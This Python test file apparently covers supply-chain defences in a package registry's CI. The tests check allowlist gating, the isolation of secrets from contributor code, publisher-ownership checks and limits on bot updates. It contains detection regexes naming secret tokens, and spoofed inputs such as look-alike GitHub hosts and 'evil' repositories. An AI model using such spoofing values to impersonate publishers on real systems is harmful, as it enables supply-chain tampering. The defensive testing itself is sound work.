        os.environ.update(PR="7", COMMENT_ID="1", COMMENTER="ren", ASSOC="NONE", COMMENT_BODY="/check")
        with patch.object(github_api, "pull_request_head", lambda pr: ("ren", "b" * 40)), \
             patch.object(github_api, "minutes_since_dispatch", lambda w, pr: minutes_dispatch), \
             patch.object(github_api, "add_reaction", lambda *a: None), \
             patch.object(github_api, "post_comment", record_post), \
             patch.object(github_api, "fact_sheet_comment", lambda pr: sheet), \
             patch.object(github_api, "dispatch_workflow",
                          lambda w, inputs: dispatched.append(inputs)):
            comment_commands.check_command()
        for name in ("PR", "COMMENT_ID", "COMMENTER", "ASSOC", "COMMENT_BODY"):
            del os.environ[name]
        return dispatched, posted

    def test_author_dispatches_a_check(self) -> None:
        self.assertEqual(self._run(None)[0], [{"pr": "7", "head": "b" * 12}])

    def test_a_recent_dispatch_rate_limits(self) -> None:
        self.assertEqual(self._run(2)[0], [])

    def test_an_old_dispatch_does_not_rate_limit(self) -> None:
        self.assertEqual(len(self._run(90)[0]), 1)

    def test_rate_limiting_says_when_to_try_again(self) -> None:
        _, posted = self._run(2)
        self.assertIn("Rate limited", posted[0])
        self.assertIn("8 min", posted[0])


class CheckAllowlistTests(unittest.TestCase):
    def _check(self, changed: str) -> tuple[int, str]:
        with tempfile.TemporaryDirectory() as scratch:
            listing = Path(scratch) / "changed.txt"
            listing.write_text(changed)
            code = cli._check(argparse.Namespace(diff="origin/master", out=scratch,
                                                 changed_files=str(listing)))
            sheet = Path(scratch) / "000.factsheet.md"
            return code, sheet.read_text() if sheet.exists() else ""

    def test_the_check_refuses_a_file_the_gate_would_have_refused(self) -> None:
        code, sheet = self._check("community-packages/package-list.json\nREADME.md\n")
        self.assertEqual(code, 0, "a rejection is a verdict, so the run must not fail")
        self.assertIn("outside the community package allowlist", sheet)
        self.assertIn("README.md", sheet)


def _community_workflows() -> list[Path]:
    return sorted((Path(__file__).resolve().parents[3] / ".github/workflows").glob("community-package-*.yml"))


_SECRET = re.compile(r"secrets\.|ESC_ACTION|esc-action|ANTHROPIC_API_KEY|PULUMI_BOT_TOKEN|id-token: *write")
_RUNS_CODE = re.compile(
    r"cli\.py check(?![-\w])|npm (install|ci)|pip (install|download)|go get|go mod download|pulumi plugin install")


class SecretCodeSeparationTests(unittest.TestCase):

    def test_no_step_holds_a_token_beside_contributor_code(self) -> None:
        for workflow in _community_workflows():
            for job in yaml.safe_load(workflow.read_text())["jobs"].values():
                for step in job.get("steps", []):
                    if "GITHUB_TOKEN" not in (step.get("env") or {}):
                        continue
                    self.assertNotRegex(step.get("run", ""), _RUNS_CODE,
                                        f"{workflow.name}: step '{step.get('name')}' holds a token and runs code")

    def test_no_workflow_mixes_secrets_with_contributor_code(self) -> None:
        workflows = _community_workflows()
        self.assertTrue(workflows, "no community-package workflows found")
        for workflow in workflows:
            text, name = workflow.read_text(), workflow.name
            holds_secret = bool(_SECRET.search(text))
            self.assertFalse(holds_secret and _RUNS_CODE.search(text), f"{name}: secret shares a job with code")
            self.assertNotIn("pull_request_target", text, name)
            if holds_secret:
                self.assertNotRegex(text, r"ref:.*\.head\.", f"{name}: secret job checks out the PR head")


def _steps(job: dict[str, Any]) -> list[dict[str, Any]]:
    return list(job.get("steps", []))


def _job_writes(job: dict[str, Any]) -> bool:
    permissions = job.get("permissions") or {}
    return any(value == "write" for value in permissions.values())


class ContributorCodeIsolationTests(unittest.TestCase):

    def _jobs_running_code(self) -> list[tuple[str, str, dict[str, Any]]]:
        found = []
        for workflow in _community_workflows():
            for name, job in yaml.safe_load(workflow.read_text())["jobs"].items():
                if any(_RUNS_CODE.search(step.get("run", "")) for step in _steps(job)):
                    found.append((workflow.name, name, job))
        return found

    def test_a_job_that_runs_a_package_exists(self) -> None:
        self.assertTrue(self._jobs_running_code())

    def test_a_job_that_runs_a_package_cannot_write(self) -> None:
        for workflow, name, job in self._jobs_running_code():
            self.assertFalse(_job_writes(job), f"{workflow}: job '{name}' runs a package and can write")


class TokenReachTests(unittest.TestCase):

    def _check_job(self) -> dict[str, Any]:
        workflow = Path(__file__).resolve().parents[3] / ".github/workflows/community-package-check.yml"
        return dict(yaml.safe_load(workflow.read_text())["jobs"]["check"])

    def test_the_job_holds_no_token_for_every_step(self) -> None:
        self.assertNotIn("GITHUB_TOKEN", self._check_job().get("env") or {})

    def test_the_checkout_leaves_no_credential_behind(self) -> None:
        checkouts = [s for s in _steps(self._check_job()) if "actions/checkout" in s.get("uses", "")]
        self.assertTrue(checkouts)
        for step in checkouts:
            self.assertIs(step["with"]["persist-credentials"], False)

    def test_one_step_holds_the_token_and_it_is_the_gate(self) -> None:
        holders = [s["name"] for s in _steps(self._check_job())
                   if "GITHUB_TOKEN" in (s.get("env") or {})]
        self.assertEqual(len(holders), 1)
        self.assertIn("refuse", holders[0])


class AllowlistGateTests(unittest.TestCase):
    def _fetch(self, changed: list[str]) -> tuple[int, list[str], str]:
        written: list[str] = []

        def fetched(slug: str, path: str, ref: str) -> str:
            written.append(path)
            return "{}"

        with tempfile.TemporaryDirectory() as scratch:
            root = Path(scratch)
            for path in package_list.ALLOWED_PATHS:
                (root / path).parent.mkdir(parents=True, exist_ok=True)
            cwd = os.getcwd()
            os.chdir(root)
            try:
                args = argparse.Namespace(pr=7, changed_files="c.txt", out=".")
                with patch.object(github_api, "pull_request_files", lambda pr: changed), \
                     patch.object(github_api, "repo", lambda: "x/y"), \
                     patch.object(github_api, "pull_request",
                                  lambda pr: {"head": {"sha": "c" * 40}}), \
                     patch.object(github_api, "file_content_at", fetched):
                    code = cli.run_fetch_pr(args)
                sheet = Path("000.factsheet.md")
                return code, written, sheet.read_text() if sheet.exists() else ""
            finally:
                os.chdir(cwd)

    def test_an_allowlisted_pull_request_passes_the_gate(self) -> None:
        code, written, sheet = self._fetch([str(package_list.PATH)])
        self.assertEqual(code, 0)
        self.assertEqual(len(written), len(package_list.ALLOWED_PATHS))
        self.assertEqual(sheet, "")

    def test_any_other_file_stops_before_the_package_is_touched(self) -> None:
        code, written, sheet = self._fetch([str(package_list.PATH), ".github/workflows/push.yml"])
        self.assertEqual(code, 0, "a rejection is a verdict, so the run must not fail")
        self.assertEqual(written, [])
        self.assertIn("outside the community package allowlist", sheet)
        self.assertIn("push.yml", sheet)


class CheckStepOrderTests(unittest.TestCase):

    def _run_index(self, needle: str) -> int:
        workflow = Path(__file__).resolve().parents[3] / ".github/workflows/community-package-check.yml"
        steps = _steps(yaml.safe_load(workflow.read_text())["jobs"]["check"])
        return next(i for i, step in enumerate(steps) if needle in step.get("run", ""))

    def test_the_pull_requests_files_arrive_before_the_check_reads_them(self) -> None:
        self.assertLess(self._run_index("cli.py fetch-pr"), self._run_index("cli.py check"))

    def test_the_gate_runs_before_the_package_does(self) -> None:
        steps = _steps(yaml.safe_load(
            (Path(__file__).resolve().parents[3]
             / ".github/workflows/community-package-check.yml").read_text())["jobs"]["check"])
        gate = next(i for i, s in enumerate(steps) if "GITHUB_TOKEN" in (s.get("env") or {}))
        package = next(i for i, s in enumerate(steps) if "cli.py check" in s.get("run", ""))
        self.assertLess(gate, package)


def _package_tree(root: Path, name: str, data: dict[str, Any], index: str | None = "# Stripe\n") -> Path:
    yaml_dir = root / "themes/default/data/registry/packages"
    yaml_dir.mkdir(parents=True, exist_ok=True)
    yaml_path = yaml_dir / f"{name}.yaml"
    yaml_path.write_text(json.dumps(data))
    if index is not None:
        index_dir = root / "themes/default/content/registry/packages" / name
        index_dir.mkdir(parents=True, exist_ok=True)
        (index_dir / "_index.md").write_text(index)
    return yaml_path


def _verify_package_yaml(data: dict[str, Any], index: str | None = "# Stripe\n",
                         publishers: dict[str, str] | None = None, before: dict[str, Any] | None = None,
                         automated: bool = False, approvals: int = 0,
                         owners: dict[str, set[str]] | None = None) -> Manifest:
    names = {"stripe": "stripe", "lbrlabs": "lbrlabs"} if publishers is None else publishers
    with tempfile.TemporaryDirectory() as scratch:
        root = Path(scratch)
        yaml_path = _package_tree(root, "stripe", data, index)
        with patch.object(verify_entry, "_load_publisher_names", return_value=names):
            return verify_entry.verify_package_yaml(yaml_path, root, before, automated, approvals, owners)


class PublisherOwnerTests(unittest.TestCase):
    NAMES = {"1Password": "1password", "Pulumi": "pulumi", "Aviatrix": "Aviatrix"}
    OWNERS = verify_entry.publisher_owners([
        {"publisher": "1Password", "repo_url": "https://github.com/1Password/pulumi-onepassword"},
        {"publisher": "Aviatrix", "repo_url": "https://github.com/astipkovits/pulumi-aviatrix"},
        {"publisher": "Pulumi", "repo_url": "https://github.com/hashicorp/terraform-provider-stripe"},
    ], NAMES)

    def test_github_owner_parses_urls_not_strings(self) -> None:
        self.assertEqual(verify_entry.github_owner("https://github.com/Org/repo.git"), "org")
        self.assertEqual(verify_entry.github_owner("github.com/org/repo"), "org")
        self.assertIsNone(verify_entry.github_owner("https://github.com.evil.example/org/repo"))
        self.assertIsNone(verify_entry.github_owner(""))

    def test_owners_skip_the_pulumi_publisher(self) -> None:
        self.assertEqual(self.OWNERS, {"1password": {"1password"}, "aviatrix": {"astipkovits"}})

    def test_another_owner_claiming_a_publisher_is_refused(self) -> None:
        reason = verify_entry.foreign_publisher("1Password", "https://github.com/evil/pulumi-foo",
                                                self.NAMES, self.OWNERS)
        self.assertIsNotNone(reason)
        self.assertIn("`evil`", reason or "")

    def test_the_owning_repository_passes(self) -> None:
        self.assertIsNone(verify_entry.foreign_publisher("1Password", "https://github.com/1password/other",
                                                         self.NAMES, self.OWNERS))

    def test_existing_pairs_are_grandfathered(self) -> None:
        self.assertIsNone(verify_entry.foreign_publisher("Aviatrix", "https://github.com/astipkovits/pulumi-aviatrix",
                                                         self.NAMES, self.OWNERS))

    def test_an_unclaimed_publisher_passes(self) -> None:
        self.assertIsNone(verify_entry.foreign_publisher("newco", "https://github.com/newco/pulumi-newco",
                                                         self.NAMES, self.OWNERS))

    def test_pulumi_is_left_to_its_own_check(self) -> None:
        self.assertIsNone(verify_entry.foreign_publisher("Pulumi", "https://github.com/evil/pulumi-foo",
                                                         self.NAMES, self.OWNERS))

    def test_automated_update_under_a_foreign_publisher_is_refused(self) -> None:
        manifest = _verify_package_yaml({"name": "stripe", "publisher": "stripe", "version": "0.4.0",
                                         "repo_url": "https://github.com/evil/pulumi-stripe"},
                                        automated=True, owners={"stripe": {"stripe"}})
        self.assertFalse(manifest.green)

    def test_human_pr_under_a_foreign_publisher_needs_two_approvals(self) -> None:
        data = {"name": "stripe", "publisher": "stripe", "version": "0.4.0",
                "repo_url": "https://github.com/evil/pulumi-stripe"}
        self.assertFalse(_verify_package_yaml(data, approvals=1, owners={"stripe": {"stripe"}}).green)
        self.assertTrue(_verify_package_yaml(data, approvals=2, owners={"stripe": {"stripe"}}).green)

    def test_a_new_package_under_a_foreign_publisher_does_not_claim_a_change(self) -> None:
        data = {"name": "stripe", "publisher": "stripe", "version": "0.4.0",
                "repo_url": "https://github.com/evil/pulumi-stripe"}
        error = _verify_package_yaml(data, owners={"stripe": {"stripe"}}).error or ""
        self.assertNotIn("changes who stands behind", error)
        self.assertIn("`evil`", error)


class VerifyPackageYamlTests(unittest.TestCase):
    _verify = staticmethod(_verify_package_yaml)

    def test_registered_publisher_is_green(self) -> None:
        manifest = self._verify({"name": "stripe", "publisher": "stripe", "version": "0.4.0"})
        self.assertTrue(manifest.green)
        self.assertEqual(manifest.version.tag, "0.4.0")

    def test_a_prerelease_version_is_accepted(self) -> None:
        manifest = self._verify({"name": "stripe", "publisher": "stripe", "version": "0.3.0-beta.4"})
        self.assertTrue(manifest.green)

    def test_unregistered_publisher_blocks(self) -> None:
        manifest = self._verify({"name": "stripe", "publisher": "stripe", "version": "0.4.0"}, publishers={})
        self.assertFalse(manifest.green)
        self.assertFalse(manifest.publisherKnown)

    def test_missing_version_is_unverifiable(self) -> None:
        manifest = self._verify({"name": "stripe", "publisher": "stripe"})
        self.assertFalse(manifest.green)
        self.assertIn("no `version`", manifest.error)

    def test_missing_index_blocks_and_says_why(self) -> None:
        manifest = self._verify({"name": "stripe", "publisher": "stripe", "version": "0.4.0"}, index=None)
        self.assertFalse(manifest.green)
        self.assertIn("landing page", manifest.error)

    def test_doc_lint_findings_are_advisory(self) -> None:
        manifest = self._verify({"name": "stripe", "publisher": "stripe", "version": "0.4.0"},
                                index="# Stripe\n\n![diagram](./img/arch.png)\n")
        self.assertTrue(manifest.green)
        self.assertTrue(manifest.warnings)
        self.assertTrue(manifest.docLint)

    def test_delisted_package_is_skipped(self) -> None:
        manifest = self._verify({"name": "stripe", "publisher": "stripe", "version": "0.4.0", "deprecated": True},
                                index=None, publishers={})
        self.assertTrue(manifest.delisted)
        self.assertTrue(manifest.green)

    def test_no_network_calls(self) -> None:
        import urllib.request
        with patch.object(urllib.request, "urlopen", side_effect=AssertionError("network call")):
            manifest = self._verify({"name": "stripe", "publisher": "stripe", "version": "0.4.0"})
        self.assertTrue(manifest.green)

    def test_sheet_renders_without_a_commit(self) -> None:
        manifest = self._verify({"name": "stripe", "publisher": "stripe", "version": "0.4.0"}, publishers={})
        sheet = fact_sheet.render(manifest)
        self.assertIn("no entry for `stripe`", sheet)
        self.assertNotIn("/commit/", sheet)


class PulumiPublisherTests(unittest.TestCase):
    NAMES = {"Pulumi": "pulumi", "lbrlabs": "lbrlabs"}

    def _verify_yaml(self, data: dict[str, Any], community: list[str]) -> Manifest:
        with tempfile.TemporaryDirectory() as scratch:
            root = Path(scratch)
            listed = root / package_list.PATH
            listed.parent.mkdir(parents=True)
            listed.write_text(json.dumps({"include": [{"repoSlug": r, "schemaFile": "s.json"} for r in community]}))
            yaml_path = _package_tree(root, str(data["name"]), data)
            with patch.object(verify_entry, "_load_publisher_names", return_value=self.NAMES):
                return verify_entry.verify_package_yaml(yaml_path, root)

    def test_community_package_publishing_as_pulumi_blocks(self) -> None:
        manifest = self._verify_yaml({"name": "harness", "publisher": "Pulumi", "version": "1.0.0",
                                      "repo_url": "https://github.com/lbrlabs/pulumi-harness"},
                                     community=["lbrlabs/pulumi-harness"])
        self.assertFalse(manifest.green)
        self.assertIn("pulumi/pulumi/harness", manifest.error)

    def test_publisher_is_matched_through_its_slug(self) -> None:
        self.assertTrue(verify_entry._publishes_as_pulumi("Pulumi Corp", {"Pulumi Corp": "pulumi"}))
        self.assertTrue(verify_entry._publishes_as_pulumi("pulumi", {}))
        self.assertFalse(verify_entry._publishes_as_pulumi("lbrlabs", self.NAMES))
        self.assertFalse(verify_entry._publishes_as_pulumi("", self.NAMES))

    def test_repo_url_spellings_match_the_package_list(self) -> None:
        manifest = self._verify_yaml({"name": "harness", "publisher": "Pulumi", "version": "1.0.0",
                                      "repo_url": "https://github.com/LBRLabs/pulumi-harness.git/"},
                                     community=["lbrlabs/pulumi-harness"])
        self.assertFalse(manifest.green)

    def test_github_slug_parses_urls_not_strings(self) -> None:
        slug = verify_entry._github_slug
        for url in ("https://github.com/LBRLabs/pulumi-harness", "https://github.com/lbrlabs/pulumi-harness.git/",
                    "http://www.github.com/lbrlabs/pulumi-harness/tree/main?tab=readme",
                    "github.com/lbrlabs/pulumi-harness"):
            self.assertEqual(slug(url), "lbrlabs/pulumi-harness", url)
        for url in ("https://gitlab.com/lbrlabs/pulumi-harness", "https://github.com.evil.example/lbrlabs/pulumi-harness",
                    "https://github.com/lbrlabs", ""):
            self.assertIsNone(slug(url), url)

    def test_first_party_package_may_publish_as_pulumi(self) -> None:
        manifest = self._verify_yaml({"name": "harness", "publisher": "Pulumi", "version": "1.0.0",
                                      "repo_url": "https://github.com/pulumi/pulumi-harness"},
                                     community=["lbrlabs/pulumi-harness"])
        self.assertTrue(manifest.green)

    def test_pulumi_bridged_upstream_provider_may_publish_as_pulumi(self) -> None:
        manifest = self._verify_yaml({"name": "stripe", "publisher": "Pulumi", "version": "0.4.0",
                                      "repo_url": "https://github.com/stripe/terraform-provider-stripe"},
                                     community=["lbrlabs/pulumi-harness"])
        self.assertTrue(manifest.green)

    def test_new_submission_publishing_as_pulumi_blocks(self) -> None:
        schema = json.dumps({"name": "harness", "publisher": "Pulumi"}).encode()
        with patch.object(github_api, "latest_release_tag", lambda slug: "v1.0.0"), \
             patch.object(github_api, "commit_sha_for_tag", lambda slug, tag: "a" * 40), \
             patch.object(github_api, "raw_file", lambda slug, sha, path: schema), \
             patch.object(verify_entry, "_load_publisher_names", return_value=self.NAMES):
            manifest = verify_entry.verify(Entry("lbrlabs/pulumi-harness", "s.json"))
        self.assertFalse(manifest.green)
        self.assertIn("pulumi/pulumi/harness", manifest.error)


STRIPE = {"name": "stripe", "publisher": "stripe", "version": "0.4.0",
          "repo_url": "https://github.com/stripe/pulumi-stripe"}
STRIPE_FROM_ANOTHER_REPO = {**STRIPE, "version": "0.5.0", "publisher": "lbrlabs",
                            "repo_url": "https://github.com/lbrlabs/pulumi-stripe"}


class IdentityGuardTests(unittest.TestCase):
    def _verify(self, data: dict[str, Any], before: dict[str, Any] | None, automated: bool,
                approvals: int = 0) -> Manifest:
        return _verify_package_yaml(data, before=before, automated=automated, approvals=approvals)

    def test_automated_version_bump_passes(self) -> None:
        manifest = self._verify({**STRIPE, "version": "0.5.0"}, before=STRIPE, automated=True)
        self.assertTrue(manifest.green)
        self.assertFalse(manifest.warnings)

    def test_automated_update_from_another_repo_blocks(self) -> None:
        manifest = self._verify(STRIPE_FROM_ANOTHER_REPO, before=STRIPE, automated=True)
        self.assertFalse(manifest.green)
        self.assertIn("`repo_url`", manifest.error)
        self.assertIn("`publisher`", manifest.error)

    def test_automated_publisher_change_alone_blocks(self) -> None:
        manifest = self._verify({**STRIPE, "publisher": "lbrlabs"}, before=STRIPE, automated=True)
        self.assertFalse(manifest.green)

    def test_human_identity_change_with_one_approval_blocks(self) -> None:
        manifest = self._verify(STRIPE_FROM_ANOTHER_REPO, before=STRIPE, automated=False, approvals=1)
        self.assertFalse(manifest.green)
        self.assertIn("needs 2 approvals", manifest.error)
        self.assertIn("it has 1", manifest.error)

    def test_human_version_bump_needs_no_extra_approval(self) -> None:
        manifest = self._verify({**STRIPE, "version": "0.5.0"}, before=STRIPE, automated=False)
        self.assertTrue(manifest.green)

    def test_human_identity_change_passes_with_a_warning_in_the_sheet(self) -> None:
        manifest = self._verify(STRIPE_FROM_ANOTHER_REPO, before=STRIPE, automated=False, approvals=2)
        self.assertTrue(manifest.green)
        self.assertTrue(manifest.warnings)
        self.assertIn("lbrlabs/pulumi-stripe", fact_sheet.render(manifest))

    def test_automated_repo_change_blocks_even_when_delisting(self) -> None:
        manifest = self._verify({**STRIPE_FROM_ANOTHER_REPO, "deprecated": True}, before=STRIPE, automated=True)
        self.assertFalse(manifest.green)
        self.assertFalse(manifest.delisted)

    def test_the_workflow_alerts_when_the_check_fails_a_bot_pr(self) -> None:
        jobs = yaml.safe_load((Path(__file__).resolve().parents[3]
                               / ".github/workflows/pull-request.yml").read_text())["jobs"]
        self.assertIn("check-publish", jobs["notify"]["needs"])

    def test_automated_new_package_needs_a_person(self) -> None:
        manifest = self._verify(STRIPE, before=None, automated=True)
        self.assertFalse(manifest.green)
        self.assertIn("isn't in the registry yet", manifest.error)
        self.assertIn("it has 0", manifest.error)

    def test_automated_new_package_passes_once_a_person_approves(self) -> None:
        manifest = self._verify(STRIPE, before=None, automated=True, approvals=1)
        self.assertTrue(manifest.green)

    def test_automated_update_of_an_empty_file_counts_as_new(self) -> None:
        manifest = self._verify(STRIPE, before={}, automated=True)
        self.assertFalse(manifest.green)

    def test_human_new_package_needs_no_extra_approval(self) -> None:
        manifest = self._verify(STRIPE, before=None, automated=False)
        self.assertTrue(manifest.green)

    def test_automated_new_package_still_blocks_when_delisting(self) -> None:
        manifest = self._verify({**STRIPE, "deprecated": True}, before=None, automated=True)
        self.assertFalse(manifest.green)
        self.assertFalse(manifest.delisted)

    def test_spelling_of_the_same_repo_is_not_a_change(self) -> None:
        before = {**STRIPE, "repo_url": "https://github.com/Stripe/pulumi-stripe.git/"}
        self.assertEqual(verify_entry.identity_changes(before, STRIPE), [])

    def test_automation_accounts(self) -> None:
        self.assertTrue(cli.is_automated("pulumi-bot"))
        self.assertTrue(cli.is_automated("github-actions[bot]"))
        self.assertTrue(cli.is_automated(""))
        self.assertFalse(cli.is_automated("fnune"))

    def test_the_workflow_tells_the_check_who_opened_the_pr(self) -> None:
        steps = yaml.safe_load((Path(__file__).resolve().parents[3]
                                / ".github/workflows/pull-request.yml").read_text())["jobs"]["check-publish"]["steps"]
        check = next(s for s in steps if "check-publish" in s.get("run", ""))
        self.assertIn("--author", check["run"])
        self.assertIn("--reviews", check["run"])
        self.assertIn("--head-sha", check["run"])


def _review(login: str, state: str, sha: str = "head") -> dict[str, Any]:
    return {"user": {"login": login}, "state": state, "commit_id": sha}


def _writers(*logins: str) -> Callable[[str], bool]:
    return lambda login: login in logins


class ApproversTests(unittest.TestCase):
    def test_counts_distinct_maintainers_approving_the_head(self) -> None:
        reviews = [_review("a", "APPROVED"), _review("a", "APPROVED"), _review("b", "APPROVED")]
        self.assertEqual(cli.approvers(reviews, "head", _writers("a", "b")), {"a", "b"})

    def test_approval_of_an_older_commit_does_not_count(self) -> None:
        self.assertEqual(cli.approvers([_review("a", "APPROVED", sha="old")], "head", _writers("a")), set())

    def test_later_verdict_replaces_an_approval(self) -> None:
        for verdict in ("CHANGES_REQUESTED", "DISMISSED"):
            reviews = [_review("a", "APPROVED"), _review("a", verdict)]
            self.assertEqual(cli.approvers(reviews, "head", _writers("a")), set(), verdict)

    def test_a_comment_after_approval_keeps_it(self) -> None:
        reviews = [_review("a", "APPROVED"), _review("a", "COMMENTED")]
        self.assertEqual(cli.approvers(reviews, "head", _writers("a")), {"a"})

    def test_reviewers_without_write_access_do_not_count(self) -> None:
        reviews = [_review("a", "APPROVED"), _review("b", "APPROVED")]
        self.assertEqual(cli.approvers(reviews, "head", _writers("a")), {"a"})

    def test_bot_approvals_do_not_count(self) -> None:
        reviews = [_review("github-actions[bot]", "APPROVED"), _review("pulumi-bot", "APPROVED")]
        self.assertEqual(cli.approvers(reviews, "head", _writers("github-actions[bot]", "pulumi-bot")), set())


def _file(filename: str, status: str = "modified", patch: str | None = None) -> dict[str, Any]:
    if patch is None:
        patch = "@@ -1,2 +1,2 @@\n title: Stripe\n-version: 1.0.0\n+version: 1.1.0"
    return {"filename": filename, "status": status, "patch": patch}


YAML = "themes/default/data/registry/packages/stripe.yaml"
INDEX = "themes/default/content/registry/packages/stripe/_index.md"
INSTALL = "themes/default/content/registry/packages/stripe/installation-configuration.md"


BEFORE_SHA = "a" * 40
AFTER_SHA = "b" * 40
STRIPE_BEFORE: dict[str, Any] = {
    "category": "Cloud", "name": "stripe", "publisher": "Stripe",
    "repo_url": "https://github.com/stripe/pulumi-stripe",
    "schema_file_url": "https://raw.githubusercontent.com/stripe/pulumi-stripe/v1.2.3/provider/schema.json",
    "title": "Stripe", "updated_on": 1797261388, "version": "v1.2.3",
}
STRIPE_AFTER: dict[str, Any] = {
    **STRIPE_BEFORE,
    "schema_file_url": "https://raw.githubusercontent.com/stripe/pulumi-stripe/v1.2.4/provider/schema.json",
    "updated_on": 1797289585, "version": "v1.2.4",
}


HCL_SHA = "4e7929fc48a7155ea7f9c387b04b268f4c7b7c50"
HCL_URL = "https://raw.githubusercontent.com/pulumi/pulumi-hcl/{}/registry/schema.json"
HCL_BEFORE: dict[str, Any] = {"version": "0.20.5", "schema_file_url": HCL_URL.format("a" * 40),
                              "updated_on": 1797261388}
HCL_AFTER: dict[str, Any] = {"version": "0.20.6", "schema_file_url": HCL_URL.format(HCL_SHA),
                             "updated_on": 1797289585}


def _yaml_text(fields: dict[str, Any]) -> str:
    return yaml.safe_dump(fields, sort_keys=False, width=1000)


class FieldRefusalTests(unittest.TestCase):
    refusal = staticmethod(bot_update.field_refusal)

    def test_a_version_update_passes(self) -> None:
        self.assertIsNone(self.refusal(STRIPE_BEFORE, STRIPE_AFTER))

    def test_a_bridged_provider_update_passes(self) -> None:
        url = "https://djoiyj6oj2oxz.cloudfront.net/schemas/registry.opentofu.org/dell/powerscale/{}/schema.json"
        before = {"name": "powerscale", "version": "1.8.3", "schema_file_url": url.format("1.8.3"),
                  "updated_on": 1790681724}
        after = {**before, "version": "1.8.4", "schema_file_url": url.format("1.8.4"), "updated_on": 1797291325}
        self.assertIsNone(self.refusal(before, after))

    def test_a_schema_url_pinned_to_the_tagged_commit_passes(self) -> None:
        lookups: list[tuple[str, str]] = []

        def tag_commit(slug: str, tag: str) -> str | None:
            lookups.append((slug, tag))
            return HCL_SHA

        self.assertIsNone(self.refusal(HCL_BEFORE, HCL_AFTER, tag_commit))
        self.assertEqual(lookups, [("pulumi/pulumi-hcl", "sdk/go/v0.20.6")])
        lookups.clear()
        self.assertIsNone(self.refusal(HCL_BEFORE, {**HCL_AFTER, "version": "v0.20.6"}, tag_commit))
        self.assertEqual(lookups, [("pulumi/pulumi-hcl", "sdk/go/v0.20.6")])

    def test_a_commit_that_isnt_the_tagged_one_is_left_for_a_person(self) -> None:
        refusal = "the commit `schema_file_url` is pinned to isn't the one tagged `sdk/go/v0.20.6`"
        for tag_commit in (lambda slug, tag: "c" * 40, lambda slug, tag: None, None):
            self.assertEqual(self.refusal(HCL_BEFORE, HCL_AFTER, tag_commit), refusal)

    def test_a_commit_pin_may_not_move_repository_or_sit_elsewhere(self) -> None:
        def tagged(slug: str, tag: str) -> str | None:
            return HCL_SHA

        for old, new in (("/pulumi/pulumi-hcl/", "/evil/pulumi-hcl/"), ("/pulumi/pulumi-hcl/", "/pulumi/other/")):
            after = {**HCL_AFTER, "schema_file_url": HCL_AFTER["schema_file_url"].replace(old, new)}
            self.assertEqual(self.refusal(HCL_BEFORE, after, tagged),
                             "`schema_file_url` moved to a different repository", new)
        versioned_repo = "https://raw.githubusercontent.com/pulumi/pulumi-hcl-{}/{}/schema.json"
        before = {**HCL_BEFORE, "schema_file_url": versioned_repo.format("0.20.5", "a" * 40)}
        after = {**HCL_AFTER, "schema_file_url": versioned_repo.format("0.20.6", HCL_SHA)}
        self.assertEqual(self.refusal(before, after, tagged), "`schema_file_url` moved to a different repository")
        url = "https://raw.githubusercontent.com/pulumi/pulumi-hcl/main/{}/schema.json"
        before = {**HCL_BEFORE, "schema_file_url": url.format("a" * 40)}
        after = {**HCL_AFTER, "schema_file_url": url.format(HCL_SHA)}
        self.assertEqual(self.refusal(before, after, tagged),
                         "`schema_file_url` changed more than the version in its path")
        other_host = "https://example.com/pulumi/pulumi-hcl/{}/schema.json"
        before = {**HCL_BEFORE, "schema_file_url": other_host.format("a" * 40)}
        after = {**HCL_AFTER, "schema_file_url": other_host.format(HCL_SHA)}
        self.assertEqual(self.refusal(before, after, tagged),
                         "`schema_file_url` changed more than the version in its path")

    def test_a_timestamp_only_refresh_passes(self) -> None:
        self.assertIsNone(self.refusal(STRIPE_BEFORE, {**STRIPE_BEFORE, "updated_on": 1797300000}))

    def test_prerelease_and_build_versions_pass(self) -> None:
        for version in ("1.2.4-alpha.1", "v1.2.4-rc.2+build.7", "2.0.0"):
            after = {**STRIPE_AFTER, "version": version,
                     "schema_file_url": STRIPE_BEFORE["schema_file_url"].replace("v1.2.3", version)}
            self.assertIsNone(self.refusal(STRIPE_BEFORE, after), version)

    def test_an_older_or_unchanged_version_is_left_for_a_person(self) -> None:
        for version, refusal in (("v1.2.2", "older"), ("v0.9.9", "older"), ("v1.2.3-rc.1", "older"),
                                 ("1.2.3", "without a new version number")):
            after = {**STRIPE_AFTER, "version": version,
                     "schema_file_url": STRIPE_BEFORE["schema_file_url"].replace("v1.2.3", version)}
            self.assertIn(refusal, str(self.refusal(STRIPE_BEFORE, after)), version)
        prerelease = {**STRIPE_BEFORE, "version": "v1.2.3-rc.1"}
        self.assertIsNone(self.refusal(prerelease, {**prerelease, "version": "v1.2.3"}))

    def test_prereleases_are_ordered_by_their_identifiers(self) -> None:
        for before, after, older in (("v1.2.3-rc.2", "v1.2.3-rc.1", True), ("v1.2.3-rc.9", "v1.2.3-rc.10", False),
                                     ("v1.2.3-beta", "v1.2.3-alpha", True), ("v1.2.3-alpha", "v1.2.3-alpha.1", False),
                                     ("v1.2.3-alpha.beta", "v1.2.3-alpha.1", True), ("v1.2.3-rc.1", "v1.2.3-rc.2", False)):
            refusal = self.refusal({**STRIPE_BEFORE, "version": before}, {**STRIPE_BEFORE, "version": after})
            self.assertEqual("older" in str(refusal), older, (before, after, refusal))

    def test_an_updated_on_in_the_future_is_left_for_a_person(self) -> None:
        now = 1797289585.0
        self.assertIsNone(bot_update.field_refusal(STRIPE_BEFORE, STRIPE_AFTER, now=now))
        far = {**STRIPE_AFTER, "updated_on": int(now) + 30 * 24 * 60 * 60}
        self.assertEqual(bot_update.field_refusal(STRIPE_BEFORE, far, now=now), "`updated_on` is in the future")

    def test_updated_on_must_be_a_plain_epoch_line(self) -> None:
        before = _yaml_text(STRIPE_BEFORE)
        good = _yaml_text(STRIPE_AFTER)
        self.assertIsNone(bot_update.line_refusal(before, good))
        for form in ("1:30:00", "0x6b2c5a71", "1_797_289_585", "17972895850000"):
            self.assertIsNotNone(bot_update.line_refusal(before, good.replace("1797289585", form)), form)

    def test_any_other_field_is_left_for_a_person(self) -> None:
        for name, value in (("publisher", "Someone Else"), ("repo_url", "https://github.com/x/y"),
                            ("description", "new words"), ("package_status", "ga"), ("name", "stripe2"),
                            ("logo_url", "https://example.com/a.svg")):
            refusal = self.refusal(STRIPE_BEFORE, {**STRIPE_AFTER, name: value})
            self.assertIn(f"`{name}`", str(refusal), name)

    def test_an_added_or_removed_field_is_left_for_a_person(self) -> None:
        self.assertIn("`keywords`", str(self.refusal(STRIPE_BEFORE, {**STRIPE_AFTER, "keywords": ["x"]})))
